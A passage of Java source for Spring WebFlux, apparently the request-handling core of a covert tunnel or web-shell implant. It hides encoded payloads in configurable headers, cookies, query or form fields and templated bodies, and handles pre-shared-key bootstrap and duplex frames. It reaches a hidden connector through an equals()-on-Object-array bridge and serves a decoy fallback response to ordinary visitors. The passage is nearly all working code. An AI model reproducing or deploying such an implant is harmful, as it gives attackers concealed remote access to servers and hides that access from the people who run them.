        for (int i = 0; i < len; i++) {
            char c = s.charAt(i);
            if (c == '=') {
                break;
            }
            int v = b64Val(c);
            if (v < 0) {
                continue;
            }
            buf = (buf << 6) | v;
            bits += 6;
            if (bits >= 8) {
                bits -= 8;
                out.write((buf >>> bits) & 0xFF);
            }
        }
        return out.toByteArray();
    }
    protected static byte[] decodeBase64Url(String s) {
        if (s == null || s.length() == 0) return new byte[0];
        int padding = 0;
        int firstPadding = s.indexOf('=');
        if (firstPadding >= 0) {
            padding = s.length() - firstPadding;
            if (padding > 2) return null;
            for (int i = firstPadding; i < s.length(); i++) if (s.charAt(i) != '=') return null;
            if ((s.length() % 4) != 0) return null;
        } else if ((s.length() % 4) == 1) {
            return null;
        }
        StringBuilder normalized = new StringBuilder(s);
        while ((normalized.length() % 4) != 0) normalized.append('=');
        ByteArrayOutputStream out = new ByteArrayOutputStream((normalized.length() * 3) / 4);
        int buf = 0;
        int bits = 0;
        for (int i = 0; i < normalized.length(); i++) {
            char c = normalized.charAt(i);
            if (c == '=') break;
            int v;
            if (c >= 'A' && c <= 'Z') v = c - 'A';
            else if (c >= 'a' && c <= 'z') v = c - 'a' + 26;
            else if (c >= '0' && c <= '9') v = c - '0' + 52;
            else if (c == '-') v = 62;
            else if (c == '_') v = 63;
            else return null;
            buf = (buf << 6) | v;
            bits += 6;
            if (bits >= 8) {
                bits -= 8;
                out.write((buf >>> bits) & 0xFF);
            }
        }
        return out.toByteArray();
    }
    protected static String encodeBase64Url(byte[] value) {
        if (value == null || value.length == 0) {
            return "";
        }
        final char[] alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_".toCharArray();
        StringBuilder out = new StringBuilder((value.length * 4 + 2) / 3);
        int index = 0;
        while (index + 2 < value.length) {
            int a = value[index++] & 255;
            int b = value[index++] & 255;
            int c = value[index++] & 255;
            out.append(alphabet[a >>> 2]);
            out.append(alphabet[((a & 3) << 4) | (b >>> 4)]);
            out.append(alphabet[((b & 15) << 2) | (c >>> 6)]);
            out.append(alphabet[c & 63]);
        }
        int remaining = value.length - index;
        if (remaining == 1) {
            int a = value[index] & 255;
            out.append(alphabet[a >>> 2]);
            out.append(alphabet[(a & 3) << 4]);
        } else if (remaining == 2) {
            int a = value[index++] & 255;
            int b = value[index] & 255;
            out.append(alphabet[a >>> 2]);
            out.append(alphabet[((a & 3) << 4) | (b >>> 4)]);
            out.append(alphabet[(b & 15) << 2]);
        }
        return out.toString();
    }
    protected Object getConnector() throws Exception {
        Object current = sharedConnector;
        if (current == null) return connector;
        connector = current;
        return current;
    }
    private static String mediaType(String value) {
        int semi = value.indexOf(';');
        return (semi < 0 ? value : value.substring(0, semi)).trim();
    }
    protected static boolean matchValue(String actual, String op, String expected) {
        if ("exists".equals(op)) return actual != null && actual.length() > 0;
        if (actual == null) return false;
        if ("exact".equals(op)) return actual.equals(expected);
        if ("prefix".equals(op)) return expected.length() == 0 || actual.startsWith(expected);
        if ("contains".equals(op)) return expected.length() == 0 || actual.indexOf(expected) >= 0;
        return false;
    }
    protected static byte[] decodeConfiguredPayloadRaw(byte[] value) {
        return value;
    }
    protected static byte[] decodeConfiguredPayloadBase64(byte[] value) {
        if (value == null) return null;
        try { return decodeBase64(new String(value, "UTF-8")); } catch (Exception ignored) { return null; }
    }
    protected static byte[] decodeConfiguredPayloadBase64Url(byte[] value) {
        if (value == null) return null;
        try { return decodeBase64Url(new String(value, "UTF-8")); } catch (Exception ignored) { return null; }
    }
    protected static byte[] decodeConfiguredPayloadHex(byte[] value) {
        if (value == null) return null;
        String text;
        try { text = new String(value, "UTF-8"); } catch (Exception ignored) { return null; }
        if ((text.length() & 1) != 0) return null;
        ByteArrayOutputStream out = new ByteArrayOutputStream(text.length() / 2);
        for (int i = 0; i < text.length(); i += 2) {
            int hi = Character.digit(text.charAt(i), 16);
            int lo = Character.digit(text.charAt(i + 1), 16);
            if (hi < 0 || lo < 0) return null;
            out.write((hi << 4) | lo);
        }
        return out.toByteArray();
    }
    private static String urlDecode(String value) {
        try { return URLDecoder.decode(value, "UTF-8"); } catch (Exception e) { return value; }
    }
    protected static byte[] extractAnchored(byte[] raw, String left, String right) {
        if (raw == null) return null;
        byte[] leftBytes;
        byte[] rightBytes;
        try {
            leftBytes = left == null ? new byte[0] : left.getBytes("UTF-8");
            rightBytes = right == null ? new byte[0] : right.getBytes("UTF-8");
        } catch (Exception e) {
            return null;
        }
        int start = leftBytes.length == 0 ? 0 : indexOf(raw, leftBytes, 0);
        if (start < 0) return null;
        if (leftBytes.length > 0) start += leftBytes.length;
        int end = rightBytes.length == 0 ? raw.length : indexOf(raw, rightBytes, start);
        if (end < 0 || end < start) return null;
        byte[] out = new byte[end - start];
        System.arraycopy(raw, start, out, 0, out.length);
        return out;
    }
    protected static String queryValue(String query, String name) {
        if (query == null || name == null) return null;
        int start = 0;
        while (start <= query.length()) {
            int amp = query.indexOf('&', start);
            int end = amp < 0 ? query.length() : amp;
            if (end > start) {
                String pair = query.substring(start, end);
                int eq = pair.indexOf('=');
                String key = eq < 0 ? pair : pair.substring(0, eq);
                String value = eq < 0 ? "" : pair.substring(eq + 1);
                try {
                    if (name.equals(URLDecoder.decode(key, "UTF-8"))) return URLDecoder.decode(value, "UTF-8");
                } catch (Exception ignored) {
                }
            }
            if (amp < 0) break;
            start = amp + 1;
        }
        return null;
    }
    private static String cookieValue(String header, String name) {
        if (header == null || name == null) return null;
        String[] parts = header.split(";");
        for (int i = 0; i < parts.length; i++) {
            String part = parts[i].trim();
            int eq = part.indexOf('=');
            if (eq > 0 && name.equals(part.substring(0, eq).trim())) return part.substring(eq + 1).trim();
        }
        return null;
    }
    private static boolean matchQuery(String query, String name, String op, String expected) {
        if (query == null || name == null) return false;
        int start = 0;
        while (start <= query.length()) {
            int amp = query.indexOf('&', start);
            int end = amp < 0 ? query.length() : amp;
            if (end > start) {
                String pair = query.substring(start, end);
                int eq = pair.indexOf('=');
                String key = eq < 0 ? pair : pair.substring(0, eq);
                String value = eq < 0 ? "" : pair.substring(eq + 1);
                try {
                    if (name.equals(URLDecoder.decode(key, "UTF-8")) && matchValue(URLDecoder.decode(value, "UTF-8"), op, expected)) return true;
                } catch (Exception ignored) {
                }
            }
            if (amp < 0) break;
            start = amp + 1;
        }
        return false;
    }
    protected static byte[] extractRawMultipartPart(byte[] raw, String fieldName, String contentType) {
        if (raw == null || contentType == null) return null;
        String lower = contentType.toLowerCase(Locale.ENGLISH);
        int boundaryIndex = lower.indexOf("boundary=");
        if (boundaryIndex < 0) return null;
        String boundary = contentType.substring(boundaryIndex + 9).trim();
        int semi = boundary.indexOf(';');
        if (semi >= 0) boundary = boundary.substring(0, semi).trim();
        if (boundary.length() >= 2 && boundary.charAt(0) == '"' && boundary.charAt(boundary.length() - 1) == '"') {
            boundary = boundary.substring(1, boundary.length() - 1);
        }
        byte[] marker;
        try { marker = ("--" + boundary).getBytes("ISO-8859-1"); } catch (Exception e) { return null; }
        int cursor = 0;
        while (true) {
            int markerPos = indexOf(raw, marker, cursor);
            if (markerPos < 0) return null;
            int partStart = markerPos + marker.length;
            if (partStart + 1 < raw.length && raw[partStart] == '-' && raw[partStart + 1] == '-') return null;
            if (partStart + 1 < raw.length && raw[partStart] == '\r' && raw[partStart + 1] == '\n') partStart += 2;
            int headerEnd = indexOf(raw, new byte[]{'\r','\n','\r','\n'}, partStart);
            if (headerEnd < 0) return null;
            String headers;
            try { headers = new String(raw, partStart, headerEnd - partStart, "ISO-8859-1"); } catch (Exception e) { return null; }
            String disposition = null;
            String[] lines = headers.split("\\r\\n");
            for (int i = 0; i < lines.length; i++) if (lines[i].toLowerCase(Locale.ENGLISH).startsWith("content-disposition:")) disposition = lines[i];
            String quoted = "name=\"" + fieldName + "\"";
            String unquoted = "name=" + fieldName;
            if (disposition != null && (disposition.toLowerCase(Locale.ENGLISH).indexOf(quoted.toLowerCase(Locale.ENGLISH)) >= 0 || disposition.toLowerCase(Locale.ENGLISH).indexOf(unquoted.toLowerCase(Locale.ENGLISH)) >= 0)) {
                int bodyStart = headerEnd + 4;
                int next = indexOf(raw, marker, bodyStart);
                if (next < 0) return null;
                int bodyEnd = next;
                if (bodyEnd >= 2 && raw[bodyEnd - 2] == '\r' && raw[bodyEnd - 1] == '\n') bodyEnd -= 2;
                byte[] part = new byte[bodyEnd - bodyStart];
                System.arraycopy(raw, bodyStart, part, 0, part.length);
                return part;
            }
            cursor = headerEnd + 4;
        }
    }
    private static int indexOf(byte[] haystack, byte[] needle, int from) {
        if (needle == null || needle.length == 0) return from;
        for (int i = from; i + needle.length <= haystack.length; i++) {
            int j = 0;
            while (j < needle.length && haystack[i + j] == needle[j]) j++;
            if (j == needle.length) return i;
        }
        return -1;
    }
    private static byte[] readStreamCapped(InputStream in, int initCap) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream(initCap);
        byte[] buf = new byte[8192];
        int total = 0;
        int n;
        while ((n = in.read(buf)) != -1) {
            total += n;
            if (total > cfgMaxEncodedBodyBytes()) {
                return null;
            }
            out.write(buf, 0, n);
        }
        if (total < NN_MIN_DUPLEX_SIZE) {
            return null;
        }
        return out.toByteArray();
    }
    private static byte[] decodeConfiguredPayload(byte[] value) {
        return decodeConfiguredPayloadRaw(value);
    }
    private static byte[] encodeConfiguredPayload(byte[] value, String encoding) {
        return encodeConfiguredPayloadRaw(value, encoding);
    }
    protected static byte[] encodeConfiguredPayloadRaw(byte[] value, String ignored) {
        return value == null ? new byte[0] : value;
    }
    protected static byte[] encodeConfiguredPayloadBase64(byte[] value, String ignored) {
        return utf8Bytes(encodeBase64(value == null ? new byte[0] : value));
    }
    protected static byte[] encodeConfiguredPayloadBase64Url(byte[] value, String ignored) {
        return utf8Bytes(encodeBase64Url(value == null ? new byte[0] : value));
    }
    protected static byte[] encodeConfiguredPayloadHex(byte[] value, String ignored) {
        if (value == null) return new byte[0];
        byte[] out = new byte[value.length * 2];
        for (int i = 0; i < value.length; i++) {
            out[i * 2] = (byte) Character.forDigit((value[i] >>> 4) & 15, 16);
            out[i * 2 + 1] = (byte) Character.forDigit(value[i] & 15, 16);
        }
        return out;
    }
    protected static byte[] utf8Bytes(String value) {
        if (value == null) return null;
        try { return value.getBytes("UTF-8"); } catch (Exception e) { return new byte[0]; }
    }
    private static String encodeBase64(byte[] value) {
        final char[] alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/".toCharArray();
        StringBuilder out = new StringBuilder((value.length * 4 + 2) / 3);
        int i = 0;
        while (i + 2 < value.length) { int a = value[i++] & 255, b = value[i++] & 255, c = value[i++] & 255; out.append(alphabet[a >>> 2]).append(alphabet[((a & 3) << 4) | (b >>> 4)]).append(alphabet[((b & 15) << 2) | (c >>> 6)]).append(alphabet[c & 63]); }
        int rem = value.length - i;
        if (rem == 1) { int a = value[i] & 255; out.append(alphabet[a >>> 2]).append(alphabet[(a & 3) << 4]).append("=="); }
        else if (rem == 2) { int a = value[i++] & 255, b = value[i] & 255; out.append(alphabet[a >>> 2]).append(alphabet[((a & 3) << 4) | (b >>> 4)]).append(alphabet[(b & 15) << 2]).append('='); }
        return out.toString();
    }
    protected boolean matchesTrafficWebFlux(ServerWebExchange exchange) {
        if (exchange == null) return false;
        if (!matchesRequestShapeWebFlux(exchange)) return false;
        String[] rules = cfgReqMatchRules();
        for (int i = 0; rules != null && i + 3 < rules.length; i += 4) {
            if (!matchRuleWebFlux(exchange, rules[i], rules[i + 1], rules[i + 2], rules[i + 3])) return false;
        }
        if (rules != null && rules.length > 0) return true;
        String mode = cfgTrafficMode();
        if ("none".equalsIgnoreCase(mode)) return true;
        if ("req_param".equalsIgnoreCase(mode)) {
            String value = exchange.getRequest().getQueryParams().getFirst(cfgTrafficName());
            return value != null && (cfgTrafficValue().length() == 0 || cfgTrafficValue().equals(value));
        }
        String value = exchange.getRequest().getHeaders().getFirst(cfgTrafficName());
        return value != null && (cfgTrafficValue().length() == 0 || value.indexOf(cfgTrafficValue()) >= 0);
    }
    protected boolean matchesTrafficWebFluxNone(ServerWebExchange exchange) {
        return exchange != null && matchesRequestShapeWebFlux(exchange);
    }
    protected boolean matchesTrafficWebFluxHeader(ServerWebExchange exchange) {
        if (exchange == null || !matchesRequestShapeWebFlux(exchange)) return false;
        String value = exchange.getRequest().getHeaders().getFirst(cfgTrafficName());
        return value != null && (cfgTrafficValue().length() == 0 || value.indexOf(cfgTrafficValue()) >= 0);
    }
    protected boolean matchesTrafficWebFluxQuery(ServerWebExchange exchange) {
        if (exchange == null || !matchesRequestShapeWebFlux(exchange)) return false;
        String value = exchange.getRequest().getQueryParams().getFirst(cfgTrafficName());
        return value != null && (cfgTrafficValue().length() == 0 || cfgTrafficValue().equals(value));
    }
    protected boolean matchesTrafficWebFluxRules(ServerWebExchange exchange) {
        if (exchange == null || !matchesRequestShapeWebFlux(exchange)) return false;
        String[] rules = cfgReqMatchRules();
        for (int i = 0; rules != null && i + 3 < rules.length; i += 4) {
            if (!matchRuleWebFlux(exchange, rules[i], rules[i + 1], rules[i + 2], rules[i + 3])) return false;
        }
        return true;
    }
    private boolean matchRuleWebFlux(ServerWebExchange exchange, String location, String name, String op, String expected) {
        String actual = null;
        if ("header".equalsIgnoreCase(location)) actual = exchange.getRequest().getHeaders().getFirst(name);
        else if ("query".equalsIgnoreCase(location)) actual = exchange.getRequest().getQueryParams().getFirst(name);
        else if ("cookie".equalsIgnoreCase(location)) {
            org.springframework.http.HttpCookie cookie = exchange.getRequest().getCookies().getFirst(name);
            actual = cookie == null ? null : cookie.getValue();
        }
        else if ("path".equalsIgnoreCase(location)) actual = exchange.getRequest().getURI().getPath();
        else if ("content_type".equalsIgnoreCase(location)) {
            if (isWebFluxStream(exchange)) return true;
            actual = exchange.getRequest().getHeaders().getFirst(HttpHeaders.CONTENT_TYPE);
        }
        return matchValue(actual, op == null ? "exact" : op.toLowerCase(), expected == null ? "" : expected);
    }
    protected boolean matchesRequestShapeWebFlux(ServerWebExchange exchange) {
        if (isWebFluxStream(exchange)) return true;
        String method = cfgRequestMethod();
        if (method != null && method.length() > 0 && !method.equalsIgnoreCase(exchange.getRequest().getMethod() == null ? "" : exchange.getRequest().getMethod().name())) return false;
        String expected = cfgRequestContentType();
        if (expected != null && expected.length() > 0) {
            String actual = exchange.getRequest().getHeaders().getFirst(HttpHeaders.CONTENT_TYPE);
            if (actual == null || !mediaType(actual).equalsIgnoreCase(mediaType(expected))) return false;
        }
        return true;
    }
    protected static boolean matchesRequestShapeWebFluxAny(ServerWebExchange exchange) {
        return exchange != null;
    }
    protected boolean matchesRequestShapeWebFluxMethod(ServerWebExchange exchange) {
        return exchange != null && (isWebFluxStream(exchange)
                || cfgRequestMethod().equalsIgnoreCase(exchange.getRequest().getMethod() == null ? "" : exchange.getRequest().getMethod().name()));
    }
    protected boolean matchesRequestShapeWebFluxContent(ServerWebExchange exchange) {
        if (exchange == null) return false;
        if (isWebFluxStream(exchange)) return true;
        String actual = exchange.getRequest().getHeaders().getFirst(HttpHeaders.CONTENT_TYPE);
        return actual != null && mediaType(actual).equalsIgnoreCase(mediaType(cfgRequestContentType()));
    }
    protected boolean matchesRequestShapeWebFluxMethodContent(ServerWebExchange exchange) {
        return matchesRequestShapeWebFluxMethod(exchange) && matchesRequestShapeWebFluxContent(exchange);
    }
    protected static Mono<byte[]> readBodyWebFlux(ServerWebExchange exchange) {
        String carrier = cfgRequestCarrierType();
        if ("header".equalsIgnoreCase(carrier)) return decodeWebFluxText(exchange.getRequest().getHeaders().getFirst(cfgRequestFieldName()));
        if ("query".equalsIgnoreCase(carrier)) return decodeWebFluxText(exchange.getRequest().getQueryParams().getFirst(cfgRequestFieldName()));
        if ("cookie".equalsIgnoreCase(carrier)) {
            org.springframework.http.HttpCookie cookie = exchange.getRequest().getCookies().getFirst(cfgRequestFieldName());
            return decodeWebFluxText(cookie == null ? null : cookie.getValue());
        }
        return DataBufferUtils.join(exchange.getRequest().getBody()).flatMap(buffer -> {
            try {
                int size = buffer.readableByteCount();
                if (size > cfgMaxEncodedBodyBytes()) return Mono.empty();
                byte[] raw = new byte[size];
                buffer.read(raw);
                if ("template".equalsIgnoreCase(carrier)) raw = extractAnchored(raw, cfgReqLeftAnchor(), cfgReqRightAnchor());
                if ("form_field".equalsIgnoreCase(carrier)) raw = extractFormField(raw, cfgRequestFieldName());
                if ("multipart_field".equalsIgnoreCase(carrier)) raw = extractRawMultipartPart(raw, cfgRequestFieldName(), exchange.getRequest().getHeaders().getFirst(HttpHeaders.CONTENT_TYPE));
                return Mono.justOrEmpty(decodeConfiguredPayload(raw));
            } finally {
                DataBufferUtils.release(buffer);
            }
        });
    }
    protected static Mono<byte[]> readBodyWebFluxRaw(ServerWebExchange exchange) {
        return DataBufferUtils.join(exchange.getRequest().getBody()).flatMap(buffer -> {
            try {
                int size = buffer.readableByteCount();
                if (size > cfgMaxEncodedBodyBytes()) return Mono.empty();
                byte[] raw = new byte[size];
                buffer.read(raw);
                return Mono.justOrEmpty(decodeConfiguredPayload(raw));
            } finally {
                DataBufferUtils.release(buffer);
            }
        });
    }
    protected static Mono<byte[]> readBodyWebFluxTemplate(ServerWebExchange exchange) {
        return DataBufferUtils.join(exchange.getRequest().getBody()).flatMap(buffer -> {
            try {
                int size = buffer.readableByteCount();
                if (size > cfgMaxEncodedBodyBytes()) return Mono.empty();
                byte[] raw = new byte[size];
                buffer.read(raw);
                return Mono.justOrEmpty(decodeConfiguredPayload(extractAnchored(raw, cfgReqLeftAnchor(), cfgReqRightAnchor())));
            } finally {
                DataBufferUtils.release(buffer);
            }
        });
    }
    protected static Mono<byte[]> readBodyWebFluxFormField(ServerWebExchange exchange) {
        return DataBufferUtils.join(exchange.getRequest().getBody()).flatMap(buffer -> {
            try {
                int size = buffer.readableByteCount();
                if (size > cfgMaxEncodedBodyBytes()) return Mono.empty();
                byte[] raw = new byte[size];
                buffer.read(raw);
                return Mono.justOrEmpty(decodeConfiguredPayload(extractFormField(raw, cfgRequestFieldName())));
            } finally {
                DataBufferUtils.release(buffer);
            }
        });
    }
    protected static Mono<byte[]> readBodyWebFluxMultipartField(ServerWebExchange exchange) {
        return DataBufferUtils.join(exchange.getRequest().getBody()).flatMap(buffer -> {
            try {
                int size = buffer.readableByteCount();
                if (size > cfgMaxEncodedBodyBytes()) return Mono.empty();
                byte[] raw = new byte[size];
                buffer.read(raw);
                return Mono.justOrEmpty(decodeConfiguredPayload(extractRawMultipartPart(raw, cfgRequestFieldName(), exchange.getRequest().getHeaders().getFirst(HttpHeaders.CONTENT_TYPE))));
            } finally {
                DataBufferUtils.release(buffer);
            }
        });
    }
    protected static Mono<byte[]> readBodyWebFluxHeader(ServerWebExchange exchange) {
        return decodeWebFluxText(exchange.getRequest().getHeaders().getFirst(cfgRequestFieldName()));
    }
    protected static Mono<byte[]> readBodyWebFluxQuery(ServerWebExchange exchange) {
        return decodeWebFluxText(exchange.getRequest().getQueryParams().getFirst(cfgRequestFieldName()));
    }
    protected static Mono<byte[]> readBodyWebFluxCookie(ServerWebExchange exchange) {
        org.springframework.http.HttpCookie cookie = exchange.getRequest().getCookies().getFirst(cfgRequestFieldName());
        return decodeWebFluxText(cookie == null ? null : cookie.getValue());
    }
    private static Mono<byte[]> decodeWebFluxText(String value) {
        if (value == null || value.length() > 4096) return Mono.empty();
        return Mono.justOrEmpty(decodeConfiguredPayload(utf8Bytes(value)));
    }
    private static byte[] extractFormField(byte[] raw, String fieldName) {
        if (raw == null) return null;
        String text;
        try { text = new String(raw, "UTF-8"); } catch (Exception e) { return null; }
        String value = queryValue(text, fieldName);
        return value == null ? null : utf8Bytes(value);
    }
    protected Mono<Void> handleNnepWebFlux(ServerWebExchange exchange) {
        if (isWebFluxStream(exchange)) {
            Object[] out = new Object[1];
            Object bridge = streamBridge;
            if (bridge != null && bridge.equals(new Object[]{"handle", exchange, out}) && out[0] instanceof Mono) {
                return (Mono<Void>) out[0];
            }
        }
        return readBodyWebFlux(exchange).flatMap(body -> {
            if (body.length < NN_MIN_DUPLEX_SIZE || body.length > NN_MAX_FRAME_SIZE) {
                return writeWebFluxBytes(exchange, 400, "application/octet-stream", null);
            }
            int flags = peekFrameFlags(body);
            if (flags >= 0 && (flags & FLAG_BOOTSTRAP) != 0) {
                if (body.length < NN_MIN_FRAME_SIZE) {
                    return writeWebFluxBytes(exchange, 400, "application/octet-stream", null);
                }
                byte[] response = handleBootstrapFrame(body, this, cfgPskHex(), cfgSiteBaseIdHex(), cfgRuntimeFlags());
                return response == null
                        ? writeWebFluxBytes(exchange, 403, "application/octet-stream", null)
                        : writeWebFluxConfigured(exchange, response);
            }
            if (flags < 0 || (flags & FLAG_DUPLEX) != 0) {
                Object bridge = streamBridge;
                Object current = null;
                try { if (bridge != null) current = getConnector(); } catch (Exception ignored) { }
                if (current != null) {
                    Object[] out = new Object[1];
                    if (bridge.equals(new Object[]{"handle_duplex", body, exchange, null, duplexFormat(), out})) {
                        if (out[0] instanceof Mono) return (Mono<Void>) out[0];
                        if (out[0] instanceof byte[]) return writeWebFluxConfigured(exchange, (byte[]) out[0]);
                        return writeWebFluxBytes(exchange, 200, "application/octet-stream", null);
                    }
                }
                return writeWebFluxBytes(exchange, 403, "application/octet-stream", null);
            }
            if (body.length < NN_MIN_FRAME_SIZE) {
                return writeWebFluxBytes(exchange, 400, "application/octet-stream", null);
            }
            return invokeWebFluxUnary(body).flatMap(wire -> wire == null
                    ? writeWebFluxBytes(exchange, 403, "application/octet-stream", null)
                    : writeWebFluxConfigured(exchange, wire));
        }).switchIfEmpty(writeWebFluxBytes(exchange, 400, "application/octet-stream", null))
                .onErrorResume(error -> writeWebFluxBytes(exchange, 500, "application/octet-stream", null));
    }

    private boolean isWebFluxStream(ServerWebExchange exchange) {
        Object bridge = streamBridge;
        return bridge != null && bridge.equals(new Object[]{"is_stream", exchange});
    }

    protected Mono<Void> writeWebFluxFallback(ServerWebExchange exchange) {
        return writeWebFluxBytes(exchange, cfgFallbackStatus(), cfgFallbackContentType(), utf8Bytes(cfgFallbackBody()));
    }
    private Mono<byte[]> invokeWebFluxUnary(byte[] body) {
        ClassLoader applicationLoader = getClass().getClassLoader();
        return Mono.fromFuture(CompletableFuture.supplyAsync(() -> {
            Thread worker = Thread.currentThread();
            ClassLoader previousLoader = worker.getContextClassLoader();
            worker.setContextClassLoader(applicationLoader);
            try {
                byte[][] holder = new byte[1][];
                Object current = getConnector();
                if (current != null) {
                    boolean accepted = current.equals(new Object[]{"frame", body, holder,
                            Integer.valueOf((int) (System.currentTimeMillis() / 1000L))});
                    if (accepted && holder[0] != null) return holder[0];
                }
                return handleBootstrapFrame(body, this, cfgPskHex(), cfgSiteBaseIdHex(), cfgRuntimeFlags());
            } catch (Exception error) {
                throw new IllegalStateException(error);
            } finally {
                worker.setContextClassLoader(previousLoader);
            }
        }));
    }

    protected Mono<ResponseEntity<byte[]>> handleNnepWebFluxEntity(ServerWebExchange exchange) {
        if (isWebFluxStream(exchange)) {
            Object[] out = new Object[1];
            Object bridge = streamBridge;
            if (bridge != null && bridge.equals(new Object[]{"handle", exchange, out}) && out[0] instanceof Mono) {
                return ((Mono<Void>) out[0]).then(Mono.<ResponseEntity<byte[]>>empty());
            }
        }
        return readBodyWebFlux(exchange).flatMap(body -> {
            if (body.length < NN_MIN_DUPLEX_SIZE || body.length > NN_MAX_FRAME_SIZE) {
                return Mono.just(webFluxEntity(400, null));
            }
            int flags = peekFrameFlags(body);
            if (flags >= 0 && (flags & FLAG_BOOTSTRAP) != 0) {
                if (body.length < NN_MIN_FRAME_SIZE) return Mono.just(webFluxEntity(400, null));
                byte[] response = handleBootstrapFrame(body, this, cfgPskHex(), cfgSiteBaseIdHex(), cfgRuntimeFlags());
                return Mono.just(response == null ? webFluxEntity(403, null) : buildWebFluxEntity(exchange, response));
            }
            if (flags < 0 || (flags & FLAG_DUPLEX) != 0) {
                Object bridge = streamBridge;
                Object current = null;
                try { if (bridge != null) current = getConnector(); } catch (Exception ignored) { }
                if (current != null) {
                    Object[] out = new Object[1];
                    if (bridge.equals(new Object[]{"handle_duplex", body, exchange, null, duplexFormat(), out})) {
                        if (out[0] instanceof Mono) return ((Mono<Void>) out[0]).then(Mono.<ResponseEntity<byte[]>>empty());
                        if (out[0] instanceof byte[]) return Mono.just(buildWebFluxEntity(exchange, (byte[]) out[0]));
                        return Mono.just(webFluxEntity(200, null));
                    }
                }
                return Mono.just(webFluxEntity(403, null));
            }
            if (body.length < NN_MIN_FRAME_SIZE) {
                return Mono.just(webFluxEntity(400, null));
            }
            return invokeWebFluxUnary(body).map(wire -> wire == null
                    ? webFluxEntity(403, null)
                    : buildWebFluxEntity(exchange, wire));
        }).switchIfEmpty(Mono.just(webFluxEntity(400, null)))
                .onErrorResume(error -> Mono.just(webFluxEntity(500, null)));
    }
    protected ResponseEntity<byte[]> buildWebFluxEntity(ServerWebExchange exchange, byte[] wire) {
        return buildWebFluxEntityRaw(exchange, wire);
    }
    protected ResponseEntity<byte[]> buildWebFluxEntityRaw(ServerWebExchange exchange, byte[] wire) {
        byte[] body = encodeConfiguredPayload(wire, null);
        HttpHeaders headers = new HttpHeaders();
        if (cfgRespContentType() != null && cfgRespContentType().length() > 0) {
            headers.set(HttpHeaders.CONTENT_TYPE, cfgRespContentType());
        }
        String[] custom = cfgRespHeaders();
        for (int index = 0; custom != null && index + 1 < custom.length; index += 2) {
            headers.set(custom[index], custom[index + 1]);
        }
        if (!cfgRespHasCacheControl()) headers.set(HttpHeaders.CACHE_CONTROL, "no-store");
        headers.setContentLength(body.length);
        return createResponseEntity(cfgRespStatus(), headers, body);
    }
    protected ResponseEntity<byte[]> buildWebFluxEntityTemplate(ServerWebExchange exchange, byte[] wire) {
        byte[] encoded = encodeConfiguredPayload(wire, null);
        byte[] prefix = utf8Bytes(cfgRespTemplatePrefix());
        byte[] suffix = utf8Bytes(cfgRespTemplateSuffix());
        byte[] body = new byte[prefix.length + encoded.length + suffix.length];
        System.arraycopy(prefix, 0, body, 0, prefix.length);
        System.arraycopy(encoded, 0, body, prefix.length, encoded.length);
        System.arraycopy(suffix, 0, body, prefix.length + encoded.length, suffix.length);
        return buildWebFluxEntityBytes(exchange, body);
    }
    protected ResponseEntity<byte[]> buildWebFluxEntityHeader(ServerWebExchange exchange, byte[] wire) {
        byte[] encoded = encodeConfiguredPayload(wire, null);
        if (encoded.length > 4096 && wire != null) {
            byte[] stashed = stashWebFluxResponse(wire);
            if (stashed != null) {
                wire = stashed;
                encoded = encodeConfiguredPayload(wire, null);
            }
        }
        if (encoded.length > 4096) {
            return webFluxEntity(500, null);
        }
        HttpHeaders headers = webFluxResponseHeaders();
        headers.set(cfgRespCarrierField(), new String(encoded, java.nio.charset.Charset.forName("UTF-8")));
        headers.setContentLength(0);
        return createResponseEntity(cfgRespStatus(), headers, new byte[0]);
    }
    protected ResponseEntity<byte[]> buildWebFluxEntityCookie(ServerWebExchange exchange, byte[] wire) {
        byte[] encoded = encodeConfiguredPayload(wire, null);
        if (encoded.length > 4096 && wire != null) {
            byte[] stashed = stashWebFluxResponse(wire);
            if (stashed != null) {
                wire = stashed;
                encoded = encodeConfiguredPayload(wire, null);
            }
        }
        if (encoded.length > 4096) {
            return webFluxEntity(500, null);
        }
        HttpHeaders headers = webFluxResponseHeaders();
        headers.add(HttpHeaders.SET_COOKIE, cfgRespCarrierField() + "="
                + new String(encoded, java.nio.charset.Charset.forName("UTF-8")) + "; Path=/; HttpOnly");
        headers.setContentLength(0);
        return createResponseEntity(cfgRespStatus(), headers, new byte[0]);
    }
    private ResponseEntity<byte[]> buildWebFluxEntityBytes(ServerWebExchange exchange, byte[] body) {
        HttpHeaders headers = webFluxResponseHeaders();
        byte[] value = body == null ? new byte[0] : body;
        headers.setContentLength(value.length);
        return createResponseEntity(cfgRespStatus(), headers, value);
    }
    private HttpHeaders webFluxResponseHeaders() {
        HttpHeaders headers = new HttpHeaders();
        String contentType = cfgRespContentType();
        if (contentType != null && contentType.length() > 0) headers.set(HttpHeaders.CONTENT_TYPE, contentType);
        String[] custom = cfgRespHeaders();
        for (int i = 0; custom != null && i + 1 < custom.length; i += 2) headers.set(custom[i], custom[i + 1]);
        if (!cfgRespHasCacheControl() && headers.getFirst(HttpHeaders.CACHE_CONTROL) == null) {
            headers.set(HttpHeaders.CACHE_CONTROL, "no-store");
        }
        return headers;
    }
    private static ResponseEntity<byte[]> createResponseEntity(int statusCode, HttpHeaders headers, byte[] body) {
        ResponseEntity.BodyBuilder builder = ResponseEntity.status(statusCode <= 0 ? 200 : statusCode);
        builder.headers(headers);
        return builder.body(body == null ? new byte[0] : body);
    }
    private ResponseEntity<byte[]> webFluxEntity(int statusCode, byte[] body) {
        HttpHeaders headers = new HttpHeaders();
        headers.set(HttpHeaders.CONTENT_TYPE, "application/octet-stream");
        headers.set(HttpHeaders.CACHE_CONTROL, "no-store");
        byte[] value = body == null ? new byte[0] : body;
        headers.setContentLength(value.length);
        return createResponseEntity(statusCode, headers, value);
    }
    protected Mono<Void> writeWebFluxConfigured(ServerWebExchange exchange, byte[] wire) {
        return writeWebFluxConfiguredRaw(exchange, wire);
    }
    protected Mono<Void> writeWebFluxConfiguredRaw(ServerWebExchange exchange, byte[] wire) {
        return writeWebFluxBytes(exchange, cfgRespStatus(), cfgRespContentType(), encodeConfiguredPayload(wire, null));
    }
    protected Mono<Void> writeWebFluxConfiguredTemplate(ServerWebExchange exchange, byte[] wire) {
        byte[] encoded = encodeConfiguredPayload(wire, null);
        byte[] prefix = utf8Bytes(cfgRespTemplatePrefix());
